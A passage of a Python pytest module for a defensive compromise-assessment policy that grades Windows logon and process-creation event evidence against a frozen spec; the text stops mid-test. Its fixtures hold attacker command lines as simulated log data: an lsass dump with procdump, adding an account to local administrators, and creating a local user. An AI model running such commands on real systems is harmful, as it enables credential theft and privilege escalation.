"""Executable tests for COMP-1.5 (frozen spec: docs/experiment_design_qwen_roles.md §5.8, active revision 4.8; §5.8 is byte-identical
to revision 4.7's).

The §5.10 table and the §5.12 matrix are parsed from the FROZEN document by the AGG test module (`TABLE`, `MATRIX`), whose
scenario builders are reused read-only (`ROWS`, never modified). AGG's fixtures were built for the verdict; two rows describe
evidence the AGG fixture does not carry, so COMP uses an enriched fixture for them (`COMP_ROWS`):
  3b "P1S + an indicator in that logon session": a Security 4688 SubjectLogonId equal to the success's TargetLogonId;
  1d "an independent follow-on attributable to the extraction": a session logon on the dump host before the dump and a post-dump
     authentication by that account from another source, carrying an indicator (CP-14).
The AGG fixtures of those rows are asserted separately: without that evidence COMP fails closed to probable.

Owner decisions OD-1 / OD-2 (2026-12-17): a 4624 before the dump establishes session CREATION, not that the session was open at
dump time; a 4688 SubjectLogonId is the CREATOR's session, not the target process's own. With the authorised field register (4624
TargetLogonId, 4688 SubjectLogonId only) neither liveness nor the target-process session is ever established. Revision 4.7
(owner-approved 2026-12-17) states both rules in §5.8 (*Session evidence*) and corrects exactly four frozen expectations from
"confirmed" to "probable": rows 1d and 3b and matrix rows T:1d and T:3b (the former frozen-table discrepancies FD-1 / FD-2). Every
expected value below is parsed from the ACTIVE document (revision 4.8, whose COMP-relevant text equals revision 4.7's);
`test_rev4_7_*` compare the ARCHIVED revision 4.7 with the archived revision 4.6, and `test_rev4_8_retains_*` shows that revision 4.8
keeps every approved COMP-1.5 change.
"""
from __future__ import annotations

import json
import random
import re
from datetime import timedelta

import pytest

import tests.unit.test_agg_policy as A
from aegis.evaluation.evidence_policy import comp
from aegis.evaluation.evidence_policy.agg import Indicator, PairDecision, V2RejectedCandidate
from aegis.evaluation.evidence_policy.comp import STATES, analyze_compromise, script_arguments

ROOT = A.ROOT
NET = r"C:\Windows\System32\net.exe"
PROCDUMP = r"C:\Tools\procdump.exe"


def run(s):
    res, c, a = s.run()
    return res, c, a, analyze_compromise(res, c, a)


def states(d):
    return {k: v.established for k, v in d.states.items()}


# ---------------------------------------------------------------------------- COMP-specific record builders (Security fields, AS-5)
def logon(uid, ts, user, src, host, lid, logon_type=3):
    return A.ev(uid, ts, event_id=4624, hostname=host, username=user, source_ip=src, provider=A.SEC, channel="Security",
                category="auth_success", metadata={"EventRecordID": A._eri(uid), "LogonType": logon_type, "TargetLogonId": lid})


def proc4688(uid, ts, pid, image, cmd, host, user, lid, ppid=5000, parent=A.EXPLORER, field="SubjectLogonId", **md):
    """A Security 4688 record. Extra metadata (`md`) is only used to show that unregistered fields are never read."""
    return A.ev(uid, ts, event_id=4688, hostname=host, username=user, process_id=pid, process_name=image, parent_process=parent,
                parent_process_id=ppid, command_line=cmd, provider=A.SEC, channel="Security", category="process_creation",
                metadata={"EventRecordID": A._eri(uid), **({field: lid} if lid is not None else {}), **md})


def comp_row_3b(lid="0x3E7A12", host="srv07", ts=400.0, field="SubjectLogonId", extra=(), ok_lid=None, **md):
    """Row 3b with the session evidence its text names: the follow-on process's 4688 SubjectLogonId = the success's
    TargetLogonId (0x3E7A12, A.auth_ok). `ok_lid` replaces the success's TargetLogonId; `extra` adds records."""
    s = A.row_3a()
    evs = [logon("ok", A.t(220), "backupadmin", "203.0.113.88", "srv07", ok_lid, logon_type=10)
           if ok_lid is not None and e.event_uid == "c:ok" else e for e in s.events]
    q = proc4688("q", A.t(ts), 5100, NET, "net.exe localgroup administrators backupadmin /add", host, "backupadmin", lid,
                 field=field, **md)
    return A.Scenario(evs + [q] + list(extra), s.proposals + [A.G("q", labels=["account_privilege_change"])])


def _stub_target_sessions(monkeypatch):
    """TEST STUB, NOT EVIDENCE: pretend each process's own session equals its creator session (what an authorised 4688 version 2
    without a Target Subject would establish), to exercise the exact-identity logic downstream of CP-13."""
    orig = comp._View.process_session

    def fake(self, pk):
        ps = orig(self, pk)
        return ps.model_copy(update=dict(target_logon_id=ps.creator_logon_id,
                                         target_status="established" if ps.creator_logon_id else "not_established"))
    monkeypatch.setattr(comp._View, "process_session", fake)


def comp_row_1d(session_src="10.20.0.50", fa_src="10.20.0.77", fa_ts=600.0, fa_user="CORP\\alice", session_ts=-1800.0,
                fp_lid="0x9F1", fp_label=True, base=None, fp_host="srv07"):
    """Row 1d with CP-14's evidence: alice had a session on adm05 before the dump (4624, 0x51A2C); after the dump an
    authentication by alice from another source on srv07 (0x9F1) carries a supported U in its own logon session."""
    s = base() if base else A.row_1d()
    evs = s.events + [logon("sl", A.t(session_ts), "CORP\\alice", session_src, "adm05", "0x51A2C"),
                      logon("fa", A.t(fa_ts), fa_user, fa_src, "srv07", "0x9F1"),
                      proc4688("fp", A.t(fa_ts + 20), 9400, NET, "net.exe user svc_x P@ss /add", fp_host, fa_user, fp_lid)]
    return A.Scenario(evs, s.proposals + ([A.G("fp", labels=["local_account_creation"])] if fp_label else []))


COMP_ROWS = {**A.ROWS, "1d": comp_row_1d, "3b": comp_row_3b}


# =========================================================================== spec binding
def test_spec_hash_matches_the_active_frozen_manifest():
    """Active revision 4.7: COMP-1.5's §5.8 text changed (Session evidence); the other five policy sections equal revision 4.6."""
    m = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_7.json").read_text(encoding="utf-8"))
    m46 = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_6.json").read_text(encoding="utf-8"))
    assert m["revision"] == "4.7" and m["design_document"]["revision"] == "4.7"
    assert comp.FROZEN_SPEC_SHA256 == m["policy_specifications"]["COMP-1.5"]["spec_sha256"] and comp.POLICY_ID == "COMP-1.5"
    assert m["policy_specifications"]["COMP-1.5"]["sections"] == ["### 5.8"]
    assert comp.FROZEN_SPEC_SHA256 != m46["policy_specifications"]["COMP-1.5"]["spec_sha256"]
    assert {k: v for k, v in m["policy_specifications"].items() if k != "COMP-1.5"} == \
        {k: v for k, v in m46["policy_specifications"].items() if k != "COMP-1.5"}
    sec = A.DOC[A.DOC.index("### 5.8 "):A.DOC.index("### 5.9 ")]
    assert "**Session evidence (normative; revision 4.7, owner decisions OD-1 and OD-2).**" in sec


# =========================================================================== revision 4.7: the four corrected expectations
REV4_6_DOC = (ROOT / "docs/archive/experiment_design_qwen_roles_rev4_6.md").read_text(encoding="utf-8")
# Revision 4.8 (2026-12-22) is the active document and changes row 8c / two matrix rows (TRIAGE gold; no COMP-relevant text), so the
# revision-4.7 change set (rows 1d / 3b, T:1d / T:3b) is compared against the ARCHIVED revision-4.7 document, not the active one.
REV4_7_DOC = (ROOT / "docs/archive/experiment_design_qwen_roles_rev4_7.md").read_text(encoding="utf-8")
CORRECTED_ROWS = ("1d", "3b")


def _table_of(doc):
    sec = doc[doc.index("### 5.10 Decision table"):doc.index("### 5.11 Failure handling")]
    return {m.group(1): (m.group(2), m.group(3), m.group(4), m.group(5), m.group(6))
            for ln in sec.splitlines()
            for m in [re.match(r"^\| (\d+[a-z]?) \| (.+?) \| (\w+) \| (\w+) \| (\w+) \| (.+) \|$", ln)] if m}


def _matrix_of(doc):
    sec = doc[doc.index("### 5.12 Policy consistency matrix"):doc.index("## 6. Conditions and comparisons")]
    return [m.groups() for ln in sec.splitlines()
            for m in [re.match(r"^\| ([A-Za-z0-9-]+) \| (.+?) \| (T:\w+|D\d) \| (.+) \|$", ln)] if m]


def test_rev4_7_changes_exactly_the_compromise_of_rows_1d_and_3b():
    old, new = _table_of(REV4_6_DOC), _table_of(REV4_7_DOC)
    assert len(old) == len(new) == 61 and set(old) == set(new)
    assert sorted(r for r in new if new[r] != old[r]) == list(CORRECTED_ROWS)
    for r in CORRECTED_ROWS:
        assert old[r][2] == "confirmed" and new[r][2] == "probable"                           # previous / active
        assert old[r][:2] + old[r][3:] == new[r][:2] + new[r][3:]                             # every other cell unchanged
        assert A.TABLE[r] == ("malicious", "probable", "critical")


def test_rev4_7_changes_exactly_the_expected_compromise_of_matrix_rows_t1d_and_t3b():
    old, new = _matrix_of(REV4_6_DOC), _matrix_of(REV4_7_DOC)
    assert len(old) == len(new) == 72
    changed = [(o, n) for o, n in zip(old, new) if o != n]
    assert [n[2] for _o, n in changed] == ["T:3b", "T:1d"]
    for o, n in changed:
        assert o[:3] == n[:3]                                                                  # rule, statement, case unchanged
        assert (o[3], n[3]) == ("malicious / confirmed / critical", "malicious / probable / critical")


def test_rev4_8_retains_every_approved_comp_change_of_revision_4_7():
    """Revision 4.8 (TRIAGE gold reconciliation) leaves §5.8 byte-identical to revision 4.7, keeps the four corrected COMP
    expectations and the same COMP-1.5 specification hash."""
    sec = lambda d: d[d.index("### 5.8 "):d.index("### 5.9 ")]                                  # noqa: E731
    assert sec(A.DOC) == sec(REV4_7_DOC)
    t = _table_of(A.DOC)
    assert t["1d"][2] == t["3b"][2] == "probable" and t["1d"][3] == t["3b"][3] == "critical"
    cases = {m[2]: m[3] for m in _matrix_of(A.DOC) if m[2] in ("T:1d", "T:3b")}
    assert cases == {"T:1d": "malicious / probable / critical", "T:3b": "malicious / probable / critical"}
    m48 = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_8.json").read_text(encoding="utf-8"))
    m47 = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_7.json").read_text(encoding="utf-8"))
    assert m48["revision"] == "4.8" and m48["policy_specifications"]["COMP-1.5"] == m47["policy_specifications"]["COMP-1.5"]
    assert comp.FROZEN_SPEC_SHA256 == m48["policy_specifications"]["COMP-1.5"]["spec_sha256"]


@pytest.mark.parametrize("row", CORRECTED_ROWS)
def test_rev4_7_corrected_rows_comp_returns_probable_and_nothing_else_changes(row):
    """The implementation returns the active value for the corrected cases; the verdict is AGG's, unchanged; every path,
    session link and limitation names only input records."""
    res, c, a, r = run(COMP_ROWS[row]())
    assert (r.verdict, r.compromise) == (a.verdict, "probable") == (_table_of(REV4_6_DOC)[row][1], _table_of(A.DOC)[row][2])
    assert r.verdict_rule == a.verdict_rule and _table_of(A.DOC)[row][3] == _table_of(REV4_6_DOC)[row][3] == "critical"
    assert all(p.level != "confirmed" for p in r.paths)
    agg_only = run(A.ROWS[row]())                                                            # the AGG fixture: same outcome
    assert (agg_only[3].verdict, agg_only[3].compromise) == ("malicious", "probable")


# =========================================================================== every frozen row and matrix case
@pytest.mark.parametrize("row", sorted(A.TABLE))
def test_every_decision_table_row_gives_its_frozen_compromise(row):
    res, c, a, r = run(COMP_ROWS[row]())
    assert a.verdict == A.TABLE[row][0]
    assert r.compromise == A.TABLE[row][1], (row, r.compromise_rule, [(p.path_id, p.level) for p in r.paths])
    assert r.verdict == a.verdict and r.verdict_rule == a.verdict_rule                 # COMP never changes the verdict


@pytest.mark.parametrize("rule,statement,case,verdict,compromise,_tri", A.MATRIX)
def test_every_consistency_matrix_row_gives_its_frozen_compromise(rule, statement, case, verdict, compromise, _tri):
    if case.startswith("T:"):
        assert A.TABLE[case[2:]][:2] == (verdict, compromise)
        r = run(COMP_ROWS[case[2:]]())[3]
    else:
        _s, res, c, a = A._draft(int(case[1:]) - 1)
        r = analyze_compromise(res, c, a)
    assert (r.verdict, r.compromise) == (verdict, compromise), (rule, case, r.compromise_rule)


@pytest.mark.parametrize("i", range(5))
def test_drafts_reproduce_their_gold_compromise(i):
    s, res, c, a = A._draft(i)
    assert analyze_compromise(res, c, a).compromise == s["gold"]["compromise_assessment"]


def test_draft5_activity_states_equal_the_frozen_draft():
    """COMP-R5: transfer and instruction never establish execution or compromise (D5)."""
    s, res, c, a = A._draft(4)
    r = analyze_compromise(res, c, a)
    assert len(r.downloads) == 1 and r.compromise == "undetermined"
    gold = s["activity_states"]
    got = states(r.downloads[0])
    assert {k: got[k] for k in gold} == gold
    assert got["file_created"] and not got["content_hash_recorded"]


def test_the_agg_fixtures_of_1d_and_3b_lack_the_evidence_and_stay_probable():
    """Attempts to reach confirmed without the required evidence fail closed."""
    r3 = run(A.ROWS["3b"]())[3]
    assert r3.compromise == "probable"
    assert [lm.kind for lm in r3.limitations] == ["logon_session_unattributed"]          # the follow-on is a Sysmon 1 start
    r1 = run(A.ROWS["1d"]())[3]
    assert r1.compromise == "probable"                                                  # validated dump; no CP-14 follow-on
    assert {p.routes[0].route for p in r1.paths} == {"S1_access_only", "S1_validated_dump"}


# =========================================================================== S1 (F-3, CP-11, CP-14)
@pytest.mark.parametrize("row,route", [("1a", "S1_access_only"), ("1e", "S1_command_only"), ("1g", "S1_access_only"),
                                       ("1h", "S1_access_only"), ("12b", "S1_access_only")])
def test_s1_without_validated_dump_is_attempted(row, route):
    r = run(A.ROWS[row]())[3]
    assert r.compromise == "attempted" and [p.routes[0].route for p in r.paths if p.routes[0].route.startswith("S1")] == [route]


def test_s1_access_basis_reports_the_allow_list_as_not_verified_g4():
    r = run(A.ROWS["1a"]())[3]
    lim = [lm for lm in r.limitations if lm.kind == "s1_allow_list_unavailable"]
    assert len(lim) == 1 and "NOT verified" in lim[0].detail


def test_validated_dump_is_probable_and_edr_dependent():
    r = run(A.ROWS["1f"]())[3]
    assert r.compromise == "probable" and r.edr_dependent and any(lm.kind == "edr_dependent" for lm in r.limitations)


def test_od1_a_4624_before_the_dump_is_session_creation_not_liveness():
    """OD-1: the complete row-1d evidence (session logon before the dump, post-dump authentication from another source, an
    indicator on the follow-on process) still gives probable: no authorised evidence shows the session open at dump time."""
    r = run(comp_row_1d())[3]
    p = next(p for p in r.paths if p.routes[0].route == "S1_validated_dump")
    assert r.compromise == "probable" and p.level == "probable" and r.edr_dependent
    lm = [x for x in r.limitations if x.kind == "session_liveness_unestablished"]
    assert len(lm) == 1 and lm[0].record_uids == ["c:dmp", "c:sl"] and "creation only" in lm[0].detail
    assert "session_end_not_observable" not in {x.kind for x in r.limitations}
    assert not r.session_links                                    # no session link is ever taken as liveness


def test_od1_no_session_created_before_the_dump_is_reported_too():
    r = run(comp_row_1d(session_ts=900.0))[3]
    lm = [x for x in r.limitations if x.kind == "session_liveness_unestablished"]
    assert r.compromise == "probable" and lm[0].record_uids == ["c:dmp"] and "0 Security 4624" in lm[0].detail


def test_od1_liveness_is_never_inferred_from_a_missing_logoff_or_chronological_proximity():
    """A session created one second before the dump, no logoff record anywhere, the follow-on one second after: still probable."""
    for kw in (dict(session_ts=7.0, fa_ts=9.0), dict(session_ts=7.0, fa_ts=9.0, fp_lid="0x51A2C")):
        assert run(comp_row_1d(**kw))[3].compromise == "probable"
    assert comp.session_live_at(logon("x", A.t(0), "CORP\\alice", "10.0.0.1", "adm05", "0x1"), A.t(1)) == "unknown"


@pytest.mark.parametrize("offset", [-3600.0, -1.0, 0.0])
def test_od1_session_liveness_is_explicitly_unknown_never_closed_or_live(offset):
    """Correction A (revision 4.7): liveness is a typed state; with the registered evidence it is "unknown" - neither "live"
    (inferred liveness) nor "ended" / False (a termination no record shows)."""
    lg = logon("x", A.t(0), "CORP\\alice", "10.0.0.1", "adm05", "0x51A2C")
    got = comp.session_live_at(lg, A.t(0) - timedelta(seconds=offset))
    assert got == "unknown" and got not in ("live", "ended") and got is not False and got is not None
    assert set(comp.SessionLiveness.__args__) == {"live", "ended", "unknown"}


def test_od1_unknown_liveness_is_reported_as_unknown_and_stays_probable():
    r = run(comp_row_1d())[3]
    lm = next(x for x in r.limitations if x.kind == "session_liveness_unestablished")
    assert "['unknown']" in lm.detail and "ended" not in lm.detail and r.compromise == "probable"


@pytest.mark.parametrize("state", ["unknown", "ended"])
def test_od1_only_an_established_live_state_could_satisfy_cp14(monkeypatch, state):
    """Even with the target-process session stubbed (NOT evidence), "unknown" or "ended" never confirms."""
    monkeypatch.setattr(comp, "session_live_at", lambda logon, t: state)
    _stub_target_sessions(monkeypatch)
    r = run(comp_row_1d())[3]
    assert r.compromise == "probable" and any(x.kind == "session_liveness_unestablished" for x in r.limitations)


def test_od1_s1_follow_on_logic_if_liveness_were_established(monkeypatch):
    """The remaining CP-14 conjuncts are exact once liveness is supplied (here by a test stub - NOT evidence): the follow-on
    indicator must be on a process whose OWN session is the authentication's; a creator-session match never suffices."""
    monkeypatch.setattr(comp, "session_live_at", lambda logon, t: "live")
    assert run(comp_row_1d())[3].compromise == "probable"         # the follow-on process has only a creator session
    _stub_target_sessions(monkeypatch)
    r = run(comp_row_1d())[3]
    ev = next(p for p in r.paths if p.level == "confirmed").routes[0].evidence
    assert r.compromise == "confirmed" and {"dump:c:dmp", "live_session_logon:c:sl", "authentication:c:fa"} <= set(ev)
    for kw in (dict(fa_src="10.20.0.50"), dict(fa_ts=4.0), dict(fa_user="CORP\\bob"), dict(session_ts=900.0),
               dict(fp_lid="0x123"), dict(fp_label=False), dict(fp_host="srv08")):
        assert run(comp_row_1d(**kw))[3].compromise == "probable", kw


@pytest.mark.parametrize("kw", [dict(fa_src="10.20.0.50"),                 # same source as the dumped session
                                dict(fa_ts=4.0),                           # authentication before the dump
                                dict(fa_user="CORP\\bob"),                 # another account (no session on adm05)
                                dict(session_ts=900.0),                    # session begins only after the dump
                                dict(fp_lid="0x123"),                      # the indicator is in another logon session
                                dict(fp_label=False)])                     # no supported indicator at all
def test_s1_follow_on_negatives_stay_probable(kw):
    assert run(comp_row_1d(**kw))[3].compromise == "probable"


def test_f3_follow_on_without_validated_dump_never_lifts_s1():
    """Row 1h plus the complete CP-14 follow-on, but no validated dump: attempted (F-3)."""
    r = run(comp_row_1d(base=A.row_1h))[3]
    assert r.compromise == "attempted"


def test_s1_on_the_download_process_uses_the_s1_rows_only_cp11():
    """S1 (dump tooling) on PI-D's own root, D's content executed: the S1 path is linked to D but stays attempted (F-3)."""
    cmd = A.DL_PLAIN + "; procdump.exe -ma lsass.exe"
    s = A.row_15b()
    evs = [A.proc("d", pid=6100, parent=A.EXPLORER, user="CORP\\bob", cmd=cmd) if e.event_uid == "c:d" else e for e in s.events]
    r = run(A.Scenario(evs, [A.G("d", labels=["credential_dumping", "ingress_tool_transfer"])]))[3]
    s1 = [p for p in r.paths if p.constituent_kinds == ["S1"]]
    assert len(s1) == 1 and s1[0].linked_downloads == ["guid|adm05|{d}"] and r.downloads[0].state("execution_observed")
    assert [(x.route, x.level) for x in s1[0].routes] == [("S1_command_only", "attempted")]


# =========================================================================== authentication patterns (P1, P1-spray, P1S, CP-13)
@pytest.mark.parametrize("row,level", [("2a", "attempted"), ("2b", "attempted"), ("3a", "probable"), ("3c", "probable")])
def test_authentication_patterns(row, level):
    assert run(A.ROWS[row]())[3].compromise == level


def test_od2_creator_session_match_is_reported_and_never_confirms():
    """4624 TargetLogonId = 4688 SubjectLogonId on the same host (creator and target sharing the logon is NOT established):
    a creator_session link, P1S stays probable, target_process_session_unestablished reported."""
    r = run(comp_row_3b())[3]
    p1s = next(p for p in r.paths if p.constituent_kinds == ["P1S"])
    assert r.compromise == "probable" and p1s.level == "probable" and not p1s.routes[0].evidence
    assert [(lk.linkage, lk.host, lk.logon_id, lk.logon_record_uid, lk.process_record_uids, lk.confirms) for lk in r.session_links] \
        == [("creator_session", "srv07", "0x3e7a12", "c:ok", ["c:q"], False)]
    assert [lm.kind for lm in r.limitations] == ["target_process_session_unestablished"]
    assert "creator's session, not the process's own" in r.limitations[0].detail


def test_od2_target_process_session_would_confirm_on_exact_identity_only(monkeypatch):
    """The P1S comparison, with a target-process session supplied by a test stub (NOT evidence): exact host + 4624 TargetLogonId."""
    _stub_target_sessions(monkeypatch)
    r = run(comp_row_3b())[3]
    assert r.compromise == "confirmed"
    assert {(lk.linkage, lk.confirms) for lk in r.session_links} == {("target_process_session", True), ("creator_session", False)}
    for kw in (dict(lid="0x3E7A13"), dict(host="srv08"), dict(ts=100.0), dict(lid=None)):
        assert run(comp_row_3b(**kw))[3].compromise == "probable", kw


@pytest.mark.parametrize("kw", [dict(lid="0x3E7A13"), dict(lid=None), dict(host="srv08"), dict(ts=100.0),
                                dict(field="LogonId")])
def test_p1s_session_negatives_stay_probable(kw):
    """Another logon id; no logon id; another host; a process before the success; a field other than 4688 SubjectLogonId."""
    assert run(comp_row_3b(**kw))[3].compromise == "probable"


def test_sysmon_logon_id_is_never_read_b1():
    s = A.row_3a()
    q = A.proc("q", ts=A.t(400), pid=5100, image=NET, parent=A.EXPLORER, user="backupadmin", host="srv07", ppid=5000,
               cmd="net.exe localgroup administrators backupadmin /add", LogonId="0x3E7A12")
    r = run(A.Scenario(s.events + [q], s.proposals + [A.G("q", labels=["account_privilege_change"])]))[3]
    assert r.compromise == "probable" and [lm.kind for lm in r.limitations] == ["logon_session_unattributed"]


# =========================================================================== OD-2: creator vs target-process session (CP-13)
def _p1s(r):
    return next(p for p in r.paths if p.constituent_kinds == ["P1S"])


def test_od2_registered_session_fields_equal_the_frozen_builder_register():
    """Only 4624 TargetLogonId and 4688 SubjectLogonId are read: exactly the frozen builder's native-field register."""
    src = (ROOT / "evaluation/scenarios/drafts_for_review/build_drafts_v7.py").read_text(encoding="utf-8")
    assert '(SEC, 4688): {"EventRecordID": SYSTEM_FIELD, "SubjectLogonId": SEC_FIELD},' in src
    assert '"TargetLogonId": SEC_FIELD' in src.split("(SEC, 4624):")[1].split("\n")[0]
    assert comp.REGISTERED_SESSION_FIELDS == {4624: ("TargetLogonId",), 4688: ("SubjectLogonId",)}


@pytest.mark.parametrize("md", [dict(Version=2, TargetLogonId="0x3E7A12"),            # v2, distinct target = the success's
                                dict(Version="2", TargetLogonId="0x3E7A12", TargetUserName="backupadmin"),
                                dict(TargetLogonId="0x3E7A12")])                      # version unknown
def test_od2_a_4688_target_logon_id_is_not_registered_and_never_read(md):
    """Creator in another session (SYSTEM 0x3E7); the record also carries a 4688 TargetLogonId equal to the success's session.
    That field (and Version) is not in the authorised register: no link of any kind, P1S stays probable."""
    r = run(comp_row_3b(lid="0x3E7", **md))[3]
    assert r.compromise == "probable" and not r.session_links
    assert [lm.kind for lm in r.limitations] == ["logon_session_unattributed"] and "another logon id" in r.limitations[0].detail


@pytest.mark.parametrize("md", [dict(Version=2, TargetLogonId="0x0"),                  # v2 without a Target Subject
                                dict(Version=2), dict(Version=1), dict(Version=0), dict()])
def test_od2_shared_logon_is_not_established_without_an_authorised_version(md):
    """Creator in the success's session; whatever the record claims about its version or Target Subject, the target process's
    own session is not established (Version is not registered and not extracted by the Phase 1 parser): creator link only."""
    r = run(comp_row_3b(**md))[3]
    assert r.compromise == "probable"
    assert [(lk.linkage, lk.confirms) for lk in r.session_links] == [("creator_session", False)]
    assert [lm.kind for lm in r.limitations] == ["target_process_session_unestablished"]


def test_od2_process_session_keeps_creator_and_target_identities_apart():
    res, c, a = comp_row_3b(Version=2, TargetLogonId="0x0").run()
    v = comp._View(res, c, a)
    pk = next(k for k in v.procs if v.procs[k].host == "srv07")
    ps = v.process_session(pk)
    assert (ps.creator_logon_id, ps.creator_status, ps.record_uids) == ("0x3e7a12", "established", ["c:q"])
    assert (ps.target_logon_id, ps.target_status) == (None, "not_established") and "OD-2" in ps.target_reason


@pytest.mark.parametrize("v_in,expected", [("0x3E7A12", ("0x3e7a12", "established")), (" 0x003e7a12 ", ("0x3e7a12", "established")),
                                           ("0xFFFFFFFFFFFFFFFF", ("0xffffffffffffffff", "established")),
                                           (None, (None, "missing")), ("", (None, "missing")), ("  ", (None, "missing")),
                                           ("0x0", (None, "no_session")), (" 0x0000000000000000 ", (None, "no_session")),
                                           ("0X0", (None, "no_session")), ("3E7A12", (None, "malformed")), ("0", (None, "malformed")),
                                           ("0x", (None, "malformed")), ("0xZZ", (None, "malformed")), ("-", (None, "malformed")),
                                           ("0x1FFFFFFFFFFFFFFFF", (None, "malformed")), (4094482, (None, "malformed")),
                                           ("0x3E7A12 0x1", (None, "malformed")), ("backupadmin", (None, "malformed"))])
def test_od2_logon_id_accepts_only_a_hex_luid(v_in, expected):
    assert comp.logon_id(v_in) == expected


@pytest.mark.parametrize("ok_lid,state", [("3E7A12", "malformed"), ("0x0", "no_session"), ("", "missing")])
def test_od2_unusable_success_logon_id_gives_no_link(ok_lid, state):
    r = run(comp_row_3b(ok_lid=ok_lid))[3]
    assert r.compromise == "probable" and not r.session_links
    lm = [x for x in r.limitations if x.kind == "logon_id_unusable"]
    assert lm and lm[0].record_uids == ["c:ok"] and state in lm[0].detail


@pytest.mark.parametrize("lid,status", [("0xZZ", "malformed"), (None, "missing"), (0x3E7A12, "malformed")])
def test_od2_unusable_creator_logon_id_gives_no_link(lid, status):
    r = run(comp_row_3b(lid=lid))[3]
    assert r.compromise == "probable" and not r.session_links
    assert [lm.kind for lm in r.limitations] == ["logon_session_unattributed"] and status in r.limitations[0].detail


def test_no_session_creator_status_is_distinct_and_gives_no_identity_or_link():
    """Correction B (revision 4.7): a 4688 SubjectLogonId of 0x0 is `no_session` (not malformed) - no identity, no link."""
    res, c, a = comp_row_3b(lid="0x0").run()
    v = comp._View(res, c, a)
    ps = v.process_session(next(k for k in v.procs if v.procs[k].host == "srv07"))
    assert (ps.creator_logon_id, ps.creator_status, ps.target_logon_id) == (None, "no_session", None)
    r = run(comp_row_3b(lid="0x0"))[3]
    assert r.compromise == "probable" and not r.session_links
    assert [lm.kind for lm in r.limitations] == ["logon_session_unattributed"] and "no_session" in r.limitations[0].detail


def test_no_session_never_links_even_with_a_stubbed_target_session(monkeypatch):
    """0x0 on both sides (success and process) never matches, also when the target session is stubbed (NOT evidence)."""
    _stub_target_sessions(monkeypatch)
    r = run(comp_row_3b(lid="0x0", ok_lid="0x0"))[3]
    assert r.compromise == "probable" and not r.session_links
    assert any(lm.kind == "logon_id_unusable" and "no_session" in lm.detail for lm in r.limitations)


def test_no_session_beside_a_real_logon_id_of_one_process_is_conflicting():
    q2 = proc4688("q2", A.t(400), 5100, NET, "net.exe localgroup administrators backupadmin /add", "srv07", "backupadmin", "0x0")
    res, c, a = comp_row_3b(extra=[q2]).run()
    v = comp._View(res, c, a)
    ps = v.process_session(next(k for k in v.procs if v.procs[k].host == "srv07"))
    assert (ps.creator_logon_id, ps.creator_status) == (None, "conflicting")
    assert not run(comp_row_3b(extra=[q2]))[3].session_links


def test_od2_conflicting_4688_logon_ids_of_one_process_give_no_identity():
    q2 = proc4688("q2", A.t(400), 5100, NET, "net.exe localgroup administrators backupadmin /add", "srv07", "backupadmin", "0x111")
    r = run(comp_row_3b(extra=[q2]))[3]
    assert r.compromise == "probable" and not r.session_links
    assert "conflicting" in next(lm for lm in r.limitations if lm.kind == "logon_session_unattributed").detail


def test_od2_a_logon_id_created_twice_on_the_host_is_ambiguous():
    dup = logon("ok2", A.t(-5000), "svc_backup", "10.0.0.9", "srv07", "0x3E7A12")
    r = run(comp_row_3b(extra=[dup]))[3]
    assert r.compromise == "probable" and not r.session_links
    lm = [x for x in r.limitations if x.kind == "logon_id_unusable"]
    assert lm and lm[0].record_uids == ["c:ok", "c:ok2"]


def test_od2_the_same_logon_id_on_another_host_is_no_collision_and_no_link():
    """Cross-host: a 4624 creating 0x3E7A12 on srv08 neither collides with srv07's session nor links a srv08 process to it."""
    other = logon("ok8", A.t(-5000), "svc_backup", "10.0.0.9", "srv08", "0x3E7A12")
    q8 = proc4688("q8", A.t(400), 6100, NET, "net.exe user x /add", "srv08", "svc_backup", "0x3E7A12")
    s = comp_row_3b(extra=[other, q8])
    r = run(A.Scenario(s.events, s.proposals + [A.G("q8", labels=["local_account_creation"])]))[3]
    assert not [x for x in r.limitations if x.kind == "logon_id_unusable"]
    assert [(lk.logon_record_uid, lk.process_record_uids) for lk in r.session_links] == [("c:ok", ["c:q"])]


def test_od2_correlation_uses_the_4624_target_logon_id_never_its_subject_logon_id():
    ok = logon("ok", A.t(220), "backupadmin", "203.0.113.88", "srv07", "0x999", logon_type=10)
    ok.metadata["SubjectLogonId"] = "0x3E7A12"
    s = comp_row_3b()
    r = run(A.Scenario([ok if e.event_uid == "c:ok" else e for e in s.events], s.proposals))[3]
    assert r.compromise == "probable" and not r.session_links


def test_od2_no_session_link_from_chronological_proximity_user_or_host():
    """Same host, same user, one second after the success, no logon id: nothing links, nothing confirms."""
    r = run(comp_row_3b(lid=None, ts=221.0))[3]
    assert r.compromise == "probable" and not r.session_links


def test_od2_comp_never_invents_evidence_for_rows_1d_and_3b():
    """Every record a COMP output names exists in the input; the enriched fixtures stay probable with the verdict unchanged."""
    for fn in (comp_row_1d, comp_row_3b, A.ROWS["1d"], A.ROWS["3b"]):
        res, c, a, r = run(fn())
        assert (r.verdict, r.compromise) == (a.verdict, "probable") == ("malicious", "probable")
        named = {u for lm in r.limitations for u in lm.record_uids}
        named |= {u for lk in r.session_links for u in [lk.logon_record_uid, *lk.process_record_uids]}
        assert named <= set(res.records)


# =========================================================================== OD-3 .. OD-7 (accepted 2026-12-17)
def test_od3_agg_fixtures_are_reused_unchanged_and_only_1d_3b_are_enriched():
    assert {k for k in COMP_ROWS if COMP_ROWS[k] is not A.ROWS[k]} == {"1d", "3b"}
    assert A.ROWS["1d"] is A.row_1d and A.ROWS["3b"] is A.row_3b


def test_od6_a_u_without_an_independent_pair_path_is_not_corroborated():
    """Row 1d's AGG fixture: S1 + a supported U that is in no pair path - the S does not corroborate it (S-only)."""
    res, c, a = A.ROWS["1d"]().run()
    v = comp._View(res, c, a)
    assert any(i.tier == "U" and v.live(i) for i in a.indicators) and v.corroborated_u == []


def test_p4_is_confirmed():
    r = run(A.ROWS["14a"]())[3]
    assert r.compromise == "confirmed" and [p.routes[0].route for p in r.paths] == ["P4"]


# =========================================================================== S2 and TI (R-6, CP-10 (b))
@pytest.mark.parametrize("row", ["8a", "8b"])
def test_s2_contact_that_is_not_download_linked_is_undetermined(row):
    r = run(A.ROWS[row]())[3]
    assert r.compromise == "undetermined" and [p.routes[0].route for p in r.paths] == ["S2_not_download_linked"]
    assert r.compromise_rule.endswith("(CP-17)")


def test_s2_on_the_download_destination_is_download_linked():
    r = run(A.ROWS["9d"]())[3]
    s2 = next(p for p in r.paths if p.constituent_kinds == ["S2"])
